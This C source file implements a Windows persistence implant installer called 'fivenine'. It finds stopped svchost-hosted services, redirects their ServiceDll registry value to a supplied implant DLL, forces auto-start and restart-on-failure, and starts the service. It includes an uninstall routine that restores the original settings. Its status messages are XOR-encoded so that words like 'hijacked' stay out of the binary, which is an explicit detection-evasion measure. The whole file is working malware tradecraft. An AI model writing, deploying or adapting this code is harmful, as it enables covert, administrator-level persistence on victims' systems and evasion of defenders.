#include "fivenine.h"
#include "fivenine_logic.h"

#include <stdio.h>
#include <stdlib.h>

/* Wait/retry budget when polling a service state. */
enum {
    FVN_WAIT_MS = 500,
    FVN_WAIT_START_ATTEMPTS = 30,
    FVN_WAIT_STOP_ATTEMPTS = 20
};

static void fvn_set_message(char *out, size_t out_len, const char *message) {
    if (out != NULL && out_len > 0U && message != NULL) {
        (void)snprintf(out, out_len, "%s", message);
    }
}

/*
 * Obfuscated status messages (XOR 0x5A). Decoded at runtime so the technique
 * names never appear in clear text in the binary.
 */
enum { FVN_MSG_KEY = 0x5A };

static const unsigned char FVN_M_ADMIN[21] = {0x3B, 0x3E, 0x37, 0x33, 0x34, 0x7A, 0x28, 0x33,
                                              0x3D, 0x32, 0x2E, 0x29, 0x7A, 0x28, 0x3F, 0x2B,
                                              0x2F, 0x33, 0x28, 0x3F, 0x3E};
static const unsigned char FVN_M_NO_CANDIDATE[56] = {
    0x34, 0x35, 0x7A, 0x3F, 0x36, 0x33, 0x3D, 0x33, 0x38, 0x36, 0x3F, 0x7A, 0x29, 0x2C,
    0x39, 0x32, 0x35, 0x29, 0x2E, 0x7A, 0x29, 0x3F, 0x28, 0x2C, 0x33, 0x39, 0x3F, 0x7A,
    0x3C, 0x35, 0x2F, 0x34, 0x3E, 0x7A, 0x72, 0x29, 0x2E, 0x35, 0x2A, 0x2A, 0x3F, 0x3E,
    0x7A, 0x71, 0x7A, 0x09, 0x3F, 0x28, 0x2C, 0x33, 0x39, 0x3F, 0x1E, 0x36, 0x36, 0x73};
static const unsigned char FVN_M_NO_BACKUP[23] = {0x34, 0x35, 0x7A, 0x29, 0x3F, 0x28, 0x2C,
                                                  0x33, 0x39, 0x3F, 0x7A, 0x38, 0x3B, 0x39, 0x31,
                                                  0x2F, 0x2A, 0x7A, 0x3C, 0x35, 0x2F, 0x34, 0x3E};
static const unsigned char FVN_M_INVALID_OS[20] = {0x33, 0x34, 0x2C, 0x3B, 0x36, 0x33, 0x3E,
                                                   0x7A, 0x15, 0x09, 0x7A, 0x33, 0x34, 0x2E, 0x3F,
                                                   0x28, 0x3C, 0x3B, 0x39, 0x3F};
static const unsigned char FVN_M_INVALID_DLL[16] = {0x33, 0x34, 0x2C, 0x3B, 0x36, 0x33, 0x3E,
                                                    0x7A, 0x1E, 0x16, 0x16, 0x7A, 0x2A, 0x3B, 0x2E,
                                                    0x32};
static const unsigned char FVN_M_HIJACK_SUFFIX[70] = {
    0x7A, 0x32, 0x33, 0x30, 0x3B, 0x39, 0x31, 0x3F, 0x3E, 0x60, 0x7A, 0x09, 0x3F, 0x28,
    0x2C, 0x33, 0x39, 0x3F, 0x1E, 0x36, 0x36, 0x77, 0x64, 0x33, 0x37, 0x2A, 0x36, 0x3B,
    0x34, 0x2E, 0x76, 0x7A, 0x3B, 0x2F, 0x2E, 0x35, 0x77, 0x29, 0x2E, 0x3B, 0x28, 0x2E,
    0x76, 0x7A, 0x28, 0x3F, 0x29, 0x2E, 0x3B, 0x28, 0x2E, 0x77, 0x35, 0x34, 0x77, 0x3C,
    0x3B, 0x33, 0x36, 0x2F, 0x28, 0x3F, 0x7A, 0x3F, 0x34, 0x3B, 0x38, 0x36, 0x3F, 0x3E};
static const unsigned char FVN_M_RESTORE_SUFFIX[44] = {
    0x7A, 0x28, 0x3F, 0x29, 0x2E, 0x35, 0x28, 0x3F, 0x3E, 0x7A, 0x72, 0x09, 0x3F, 0x28,
    0x2C, 0x33, 0x39, 0x3F, 0x1E, 0x36, 0x36, 0x7A, 0x71, 0x7A, 0x35, 0x28, 0x33, 0x3D,
    0x33, 0x34, 0x3B, 0x36, 0x7A, 0x29, 0x2E, 0x3B, 0x28, 0x2E, 0x7A, 0x2E, 0x23, 0x2A,
    0x3F, 0x73};
static const unsigned char FVN_M_SCM_PREFIX[26] = {
    0x15, 0x2A, 0x3F, 0x34, 0x09, 0x19, 0x17, 0x3B, 0x34, 0x3B, 0x3D, 0x3F, 0x28,
    0x7A, 0x3C, 0x3B, 0x33, 0x36, 0x3F, 0x3E, 0x7A, 0x72, 0x3F, 0x28, 0x28, 0x67};
/* Failure-path words (XOR 0x5A); "hijacked"/"restore" never appear in the clear. */
static const unsigned char FVN_W_RESTORE_FAILED[14] = {
    0x28, 0x3F, 0x29, 0x2E, 0x35, 0x28, 0x3F, 0x7A, 0x3C, 0x3B, 0x33, 0x36, 0x3F, 0x3E};
static const unsigned char FVN_W_BACKUP_PRESERVED[16] = {
    0x38, 0x3B, 0x39, 0x31, 0x2F, 0x2A, 0x7A, 0x2A, 0x28, 0x3F, 0x29, 0x3F, 0x28, 0x2C,
    0x3F, 0x3E};
static const unsigned char FVN_W_HIJACK_START_FAIL[25] = {
    0x32, 0x33, 0x30, 0x3B, 0x39, 0x31, 0x3F, 0x3E, 0x7A, 0x38, 0x2F, 0x2E, 0x7A, 0x29,
    0x2E, 0x3B, 0x28, 0x2E, 0x7A, 0x3C, 0x3B, 0x33, 0x36, 0x3F, 0x3E};

static void fvn_msg_decode(char *out, const unsigned char *encoded, size_t len) {
    for (size_t i = 0U; i < len; i++) {
        out[i] = (char)(encoded[i] ^ FVN_MSG_KEY);
    }
    out[len] = '\0';
}

static void fvn_set_msg(char *out, size_t out_len, const unsigned char *encoded,
                        size_t encoded_len) {
    char message[128] = {0};
    fvn_msg_decode(message, encoded, encoded_len);
    fvn_set_message(out, out_len, message);
}

static void fvn_report_svc(char *out, size_t out_len, const unsigned char *suffix_encoded,
                           size_t suffix_len, const char *name) {
    char suffix[128] = {0};
    fvn_msg_decode(suffix, suffix_encoded, suffix_len);
    (void)snprintf(out, out_len, "svc=%s%s", name, suffix);
}

static bool fvn_copy_string(char *dst, size_t dst_len, const char *src) {
    if (dst == NULL || dst_len == 0U || src == NULL) {
        return false;
    }

    const int written = snprintf(dst, dst_len, "%s", src);
    return written >= 0 && (size_t)written < dst_len;
}

static void fvn_service_list_free(fvn_service_list_s *list) {
    if (list == NULL) {
        return;
    }

    for (size_t i = 0U; i < list->count; i++) {
        free(list->names[i]);
    }
    free(list->names);
    free(list->stopped);
    list->names = NULL;
    list->stopped = NULL;
    list->count = 0U;
}

static bool fvn_wait_state(const fvn_os_ops_s *ops, void *scm, const char *name,
                           uint32_t desired, int attempts) {
    if (ops == NULL || scm == NULL || name == NULL || attempts <= 0) {
        return false;
    }

    for (int attempt = 0; attempt < attempts; attempt++) {
        uint32_t state = 0U;
        if (ops->query_status(scm, name, &state) && state == desired) {
            return true;
        }
        if (state == FVN_SERVICE_STOPPED && desired != FVN_SERVICE_STOPPED) {
            return false;
        }
        ops->sleep_ms((uint32_t)FVN_WAIT_MS);
    }

    return false;
}

static bool fvn_start_service(const fvn_os_ops_s *ops, void *scm, const char *name) {
    if (ops == NULL || scm == NULL || name == NULL) {
        return false;
    }

    if (!ops->start_service(scm, name)) {
        return false;
    }
    return fvn_wait_state(ops, scm, name, FVN_SERVICE_RUNNING, FVN_WAIT_START_ATTEMPTS);
}

static bool fvn_stop_service(const fvn_os_ops_s *ops, void *scm, const char *name) {
    if (ops == NULL || scm == NULL || name == NULL) {
        return false;
    }

    if (!ops->stop_service(scm, name)) {
        return false;
    }
    return fvn_wait_state(ops, scm, name, FVN_SERVICE_STOPPED, FVN_WAIT_STOP_ATTEMPTS);
}

static bool fvn_candidate_from_service(const fvn_os_ops_s *ops, void *scm,
                                       const char *service_name, bool require_auto,
                                       const char *implant_dll, fvn_candidate_s *candidate) {
    if (ops == NULL || scm == NULL || service_name == NULL || candidate == NULL) {
        return false;
    }

    char binary[FIVENINE_DLL_PATH_MAX] = {0};
    uint32_t start_type = FVN_START_DEMAND;
    if (!ops->query_config(scm, service_name, binary, sizeof(binary), &start_type)) {
        return false;
    }

    char dll[FIVENINE_DLL_PATH_MAX] = {0};
    uint32_t dll_type = FVN_REG_EXPAND_SZ;
    if (!ops->service_read_dll(service_name, dll, sizeof(dll), &dll_type)) {
        dll[0] = '\0';
    }

    const fivenine_candidate_info_s info = {
        .binary_path = binary,
        .dll = dll,
        .has_dll = dll[0] != '\0',
        .is_disabled = start_type == FVN_START_DISABLED,
        .is_auto_start = start_type == FVN_START_AUTO,
    };
    if (!fivenine_candidate_eligible(&info, require_auto, implant_dll)) {
        return false;
    }

    if (!fvn_copy_string(candidate->name, sizeof(candidate->name), service_name) ||
        !fvn_copy_string(candidate->dll, sizeof(candidate->dll), dll)) {
        return false;
    }
    candidate->dll_type = dll_type;
    candidate->start_type = start_type;
    return true;
}

/* Only stopped svchost services with an existing ServiceDll are eligible. */
static bool fvn_find_candidate(const fvn_os_ops_s *ops, void *scm, bool require_auto,
                               const char *implant_dll, fvn_candidate_s *candidate) {
    if (ops == NULL || scm == NULL || candidate == NULL) {
        return false;
    }

    fvn_service_list_s list = {0};
    if (!ops->enum_services(scm, &list)) {
        return false;
    }

    bool found = false;
    for (size_t i = 0U; i < list.count; i++) {
        if (list.stopped[i] == 0U) {
            continue;
        }
        if (fivenine_is_blocked(list.names[i])) {
            continue;
        }
        if (fvn_candidate_from_service(ops, scm, list.names[i], require_auto, implant_dll,
                                       candidate)) {
            found = true;
            break;
        }
    }

    fvn_service_list_free(&list);
    return found;
}

/* Full mode: save state, hijack ServiceDll, set auto-start/restart, start. */
static fivenine_status_e fvn_apply_full_hijack(const fvn_os_ops_s *ops, void *scm,
                                               const fvn_candidate_s *candidate,
                                               const char *dll_path) {
    if (ops == NULL || scm == NULL || candidate == NULL || dll_path == NULL) {
        return FIVENINE_ERR_PARAM;
    }

    if (!ops->backup_save(candidate)) {
        return FIVENINE_ERR_BACKUP;
    }
    if (!ops->service_write_dll(candidate->name, dll_path, FVN_REG_EXPAND_SZ)) {
        (void)ops->backup_delete();
        return FIVENINE_ERR_MODIFY;
    }

    if (!ops->set_start_type(scm, candidate->name, FVN_START_AUTO) ||
        !fvn_start_service(ops, scm, candidate->name)) {
        return FIVENINE_ERR_START;
    }

    /* Failure actions are best-effort: a protected service must not abort the
     * hijack just because RESTART-on-failure cannot be configured. */
    (void)ops->set_failure_restart(scm, candidate->name, true);

    return FIVENINE_OK;
}

/*
 * Restore before stopping: the service may host this payload thread, which
 * must already have written the restored registry state.
 */
static fivenine_status_e fvn_restore_full(const fvn_os_ops_s *ops, void *scm,
                                          const char *service_name, const char *original_dll,
                                          uint32_t original_type, uint32_t original_start) {
    if (ops == NULL || scm == NULL || service_name == NULL || original_dll == NULL) {
        return FIVENINE_ERR_PARAM;
    }

    if (!ops->set_start_type(scm, service_name, original_start)) {
        return FIVENINE_ERR_MODIFY;
    }

    (void)ops->set_failure_restart(scm, service_name, false);

    if (!ops->service_write_dll(service_name, original_dll, original_type)) {
        return FIVENINE_ERR_MODIFY;
    }
    if (!ops->backup_delete()) {
        return FIVENINE_ERR_MODIFY;
    }

    (void)fvn_stop_service(ops, scm, service_name);
    return FIVENINE_OK;
}

static void fvn_report_restore(const fvn_os_ops_s *ops, char *info_out, size_t info_len,
                               const char *service_name, fivenine_status_e status) {
    if (ops == NULL || info_out == NULL || info_len == 0U || service_name == NULL) {
        return;
    }

    if (status == FIVENINE_OK) {
        fvn_report_svc(info_out, info_len, FVN_M_RESTORE_SUFFIX, sizeof(FVN_M_RESTORE_SUFFIX),
                       service_name);
    } else {
        char failed[24] = {0};
        char kept[24] = {0};
        fvn_msg_decode(failed, FVN_W_RESTORE_FAILED, sizeof(FVN_W_RESTORE_FAILED));
        fvn_msg_decode(kept, FVN_W_BACKUP_PRESERVED, sizeof(FVN_W_BACKUP_PRESERVED));
        (void)snprintf(info_out, info_len, "svc=%s %s (err=%lu, %s)", service_name, failed,
                       (unsigned long)ops->last_error(), kept);
    }
}

fivenine_status_e fivenine_svc_install_ops(const fvn_os_ops_s *ops, const char *dll_path,
                                           char *info_out, size_t info_len) {
    if (ops == NULL) {
        fvn_set_msg(info_out, info_len, FVN_M_INVALID_OS, sizeof(FVN_M_INVALID_OS));
        return FIVENINE_ERR_PARAM;
    }
    if (dll_path == NULL || dll_path[0] == '\0') {
        fvn_set_msg(info_out, info_len, FVN_M_INVALID_DLL, sizeof(FVN_M_INVALID_DLL));
        return FIVENINE_ERR_PARAM;
    }
    if (!ops->is_elevated()) {
        fvn_set_msg(info_out, info_len, FVN_M_ADMIN, sizeof(FVN_M_ADMIN));
        return FIVENINE_ERR_NOT_ADMIN;
    }

    void *scm = ops->scm_open(true);
    if (scm == NULL) {
        if (info_out != NULL && info_len > 0U) {
            char scm_prefix[64] = {0};
            fvn_msg_decode(scm_prefix, FVN_M_SCM_PREFIX, sizeof(FVN_M_SCM_PREFIX));
            (void)snprintf(info_out, info_len, "%s%lu)", scm_prefix,
                           (unsigned long)ops->last_error());
        }
        return FIVENINE_ERR_NO_SCM;
    }

    fvn_candidate_s candidate = {0};
    const fivenine_status_e status =
        fvn_find_candidate(ops, scm, false, dll_path, &candidate)
            ? fvn_apply_full_hijack(ops, scm, &candidate, dll_path)
            : FIVENINE_ERR_NO_CANDIDAT;
    ops->scm_close(scm);

    if (info_out != NULL && info_len > 0U) {
        if (status == FIVENINE_OK) {
            fvn_report_svc(info_out, info_len, FVN_M_HIJACK_SUFFIX,
                           sizeof(FVN_M_HIJACK_SUFFIX), candidate.name);
        } else if (status == FIVENINE_ERR_NO_CANDIDAT) {
            fvn_set_msg(info_out, info_len, FVN_M_NO_CANDIDATE, sizeof(FVN_M_NO_CANDIDATE));
        } else {
            char failed[32] = {0};
            fvn_msg_decode(failed, FVN_W_HIJACK_START_FAIL, sizeof(FVN_W_HIJACK_START_FAIL));
            (void)snprintf(info_out, info_len, "svc=%s %s (err=%lu)", candidate.name, failed,
                           (unsigned long)ops->last_error());
        }
    }

    return status;
}

fivenine_status_e fivenine_svc_uninstall_ops(const fvn_os_ops_s *ops, char *info_out,
                                             size_t info_len) {
    if (ops == NULL) {
        fvn_set_msg(info_out, info_len, FVN_M_INVALID_OS, sizeof(FVN_M_INVALID_OS));
        return FIVENINE_ERR_PARAM;
    }
    if (!ops->is_elevated()) {
        fvn_set_msg(info_out, info_len, FVN_M_ADMIN, sizeof(FVN_M_ADMIN));
        return FIVENINE_ERR_NOT_ADMIN;
    }

    char service_name[FIVENINE_NAME_MAX] = {0};
    char original_dll[FIVENINE_DLL_PATH_MAX] = {0};
    uint32_t original_type = FVN_REG_EXPAND_SZ;
    uint32_t original_start = FVN_START_DEMAND;

    if (!ops->backup_load(service_name, sizeof(service_name), original_dll, sizeof(original_dll),
                          &original_start, &original_type)) {
        fvn_set_msg(info_out, info_len, FVN_M_NO_BACKUP, sizeof(FVN_M_NO_BACKUP));
        return FIVENINE_ERR_NO_STATE;
    }

    void *scm = ops->scm_open(false);
    if (scm == NULL) {
        if (info_out != NULL && info_len > 0U) {
            char scm_prefix[64] = {0};
            fvn_msg_decode(scm_prefix, FVN_M_SCM_PREFIX, sizeof(FVN_M_SCM_PREFIX));
            (void)snprintf(info_out, info_len, "%s%lu)", scm_prefix,
                           (unsigned long)ops->last_error());
        }
        return FIVENINE_ERR_NO_SCM;
    }

    const fivenine_status_e status =
        fvn_restore_full(ops, scm, service_name, original_dll, original_type, original_start);
    ops->scm_close(scm);

    fvn_report_restore(ops, info_out, info_len, service_name, status);
    return status;
}
